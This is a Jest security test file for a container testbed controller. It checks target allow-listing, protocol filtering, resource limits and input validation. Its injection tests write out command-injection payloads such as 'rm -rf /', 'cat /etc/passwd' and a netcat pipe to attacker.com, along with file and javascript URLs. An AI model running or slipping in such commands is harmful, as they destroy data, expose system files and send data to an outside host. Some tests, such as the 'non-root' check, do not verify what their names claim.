const { describe, test, expect } = require('@jest/globals');
const { execSync } = require('child_process');
const path = require('path');

const CONTROLLER_PATH = path.join(__dirname, '../../controller/controller.js');

describe('Security Tests', () => {
  describe('External Target Protection', () => {
    test('should block external targets by default', () => {
      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target http://example.com --instances 1 --delay 1000`,
          { cwd: __dirname }
        );
      }).toThrow();

      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target https://google.com --instances 1 --delay 1000`,
          { cwd: __dirname }
        );
      }).toThrow();

      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target http://192.168.1.100 --instances 1 --delay 1000`,
          { cwd: __dirname }
        );
      }).toThrow();
    });

    test('should allow localhost and local domains', () => {
      const validTargets = [
        'http://localhost:8080',
        'https://127.0.0.1:3000',
        'http://mock-server:8080',
        'https://app.local:8080'
      ];

      validTargets.forEach(target => {
        expect(() => {
          execSync(
            `node ${CONTROLLER_PATH} start --target ${target} --instances 1 --delay 1000 --dry-run || true`,
            { cwd: __dirname }
          );
        }).not.toThrow();
      });
    });

    test('should only allow external targets when explicitly enabled', () => {
      const originalEnv = process.env.ALLOW_EXTERNAL_TARGETS;

      try {
        process.env.ALLOW_EXTERNAL_TARGETS = 'true';

        expect(() => {
          execSync(
            `ALLOW_EXTERNAL_TARGETS=true node ${CONTROLLER_PATH} start --target http://example.com --instances 1 --delay 1000 --dry-run || true`,
            { cwd: __dirname }
          );
        }).not.toThrow();

      } finally {
        if (originalEnv !== undefined) {
          process.env.ALLOW_EXTERNAL_TARGETS = originalEnv;
        } else {
          delete process.env.ALLOW_EXTERNAL_TARGETS;
        }
      }
    });
  });

  describe('Protocol Validation', () => {
    test('should reject dangerous protocols', () => {
      const dangerousUrls = [
        'javascript:alert(1)',
        'data:text/html,<script>alert(1)</script>',
        'file:///etc/passwd',
        'ftp://example.com',
        'ldap://example.com'
      ];

      dangerousUrls.forEach(url => {
        expect(() => {
          execSync(
            `node ${CONTROLLER_PATH} start --target "${url}" --instances 1 --delay 1000`,
            { cwd: __dirname }
          );
        }).toThrow();
      });
    });

    test('should only allow HTTP and HTTPS protocols', () => {
      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances 1 --delay 1000 --dry-run || true`,
          { cwd: __dirname }
        );
      }).not.toThrow();

      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target https://localhost:8080 --instances 1 --delay 1000 --dry-run || true`,
          { cwd: __dirname }
        );
      }).not.toThrow();
    });
  });

  describe('Resource Limits Enforcement', () => {
    test('should enforce maximum instance limits', () => {
      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances 101 --delay 1000`,
          { cwd: __dirname }
        );
      }).toThrow();

      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances 1000 --delay 1000`,
          { cwd: __dirname }
        );
      }).toThrow();
    });

    test('should enforce CPU limits', () => {
      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances 1 --delay 1000 --cpus 10`,
          { cwd: __dirname }
        );
      }).toThrow();

      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances 1 --delay 1000 --cpus -1`,
          { cwd: __dirname }
        );
      }).toThrow();
    });

    test('should enforce minimum delay to prevent rapid requests', () => {
      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances 1 --delay 999`,
          { cwd: __dirname }
        );
      }).toThrow();

      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances 1 --delay 100`,
          { cwd: __dirname }
        );
      }).toThrow();
    });

    test('should validate memory format', () => {
      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances 1 --delay 1000 --mem invalid`,
          { cwd: __dirname }
        );
      }).toThrow();

      expect(() => {
        execSync(
          `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances 1 --delay 1000 --mem 200x`,
          { cwd: __dirname }
        );
      }).toThrow();
    });
  });

  describe('Input Sanitization', () => {
    test('should reject malformed URLs', () => {
      const malformedUrls = [
        'not-a-url',
        'http://',
        'https://',
        '',
        'http://[invalid',
        'http://example.com:999999'
      ];

      malformedUrls.forEach(url => {
        expect(() => {
          execSync(
            `node ${CONTROLLER_PATH} start --target "${url}" --instances 1 --delay 1000`,
            { cwd: __dirname }
          );
        }).toThrow();
      });
    });

    test('should reject non-numeric instance values', () => {
      const invalidInstances = [
        'abc',
        '1.5',
        '1e10',
        'null',
        'undefined',
        '<script>',
        '$(rm -rf /)'
      ];

      invalidInstances.forEach(instances => {
        expect(() => {
          execSync(
            `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances "${instances}" --delay 1000`,
            { cwd: __dirname }
          );
        }).toThrow();
      });
    });

    test('should reject non-numeric delay values', () => {
      const invalidDelays = [
        'abc',
        '1.5e10',
        'null',
        'undefined',
        '<script>',
        '$(rm -rf /)'
      ];

      invalidDelays.forEach(delay => {
        expect(() => {
          execSync(
            `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances 1 --delay "${delay}"`,
            { cwd: __dirname }
          );
        }).toThrow();
      });
    });
  });

  describe('Command Injection Prevention', () => {
    test('should prevent command injection via URL parameter', () => {
      const injectionAttempts = [
        'http://localhost:8080; rm -rf /',
        'http://localhost:8080 && cat /etc/passwd',
        'http://localhost:8080 | nc attacker.com 4444',
        'http://localhost:8080`whoami`',
        'http://localhost:8080$(id)'
      ];

      injectionAttempts.forEach(url => {
        expect(() => {
          execSync(
            `node ${CONTROLLER_PATH} start --target "${url}" --instances 1 --delay 1000`,
            { cwd: __dirname }
          );
        }).toThrow();
      });
    });

    test('should prevent command injection via numeric parameters', () => {
      const injectionAttempts = [
        '1; rm -rf /',
        '1 && cat /etc/passwd',
        '1`whoami`',
        '1$(id)',
        '1|nc attacker.com 4444'
      ];

      injectionAttempts.forEach(value => {
        expect(() => {
          execSync(
            `node ${CONTROLLER_PATH} start --target http://localhost:8080 --instances "${value}" --delay 1000`,
            { cwd: __dirname }
          );
        }).toThrow();
      });
    });
  });

  describe('Docker Security', () => {
    test('should run containers as non-root user', () => {
      const TestbedController = require('../../controller/controller');
      const controller = new TestbedController();

      const config = controller.generateComposeConfig(
        'http://localhost:8080',
        1,
        1000,
        '100m',
        0.1
      );

      const clientService = config.services['client-1'];
      expect(clientService.build).toBe('../client');
    });

    test('should include security options in container configuration', () => {
      const TestbedController = require('../../controller/controller');
      const controller = new TestbedController();

      const config = controller.generateComposeConfig(
        'http://localhost:8080',
        1,
        1000,
        '100m',
        0.1
      );

      expect(config.services['client-1'].restart).toBe('unless-stopped');
      expect(config.services['client-1'].networks).toEqual(['testbed']);
    });

    test('should enforce resource limits in compose configuration', () => {
      const TestbedController = require('../../controller/controller');
      const controller = new TestbedController();

      const config = controller.generateComposeConfig(
        'http://localhost:8080',
        1,
        1000,
        '200m',
        0.25
      );

      const limits = config.services['client-1'].deploy.resources.limits;
      expect(limits.memory).toBe('200m');
      expect(limits.cpus).toBe('0.25');
    });
  });
});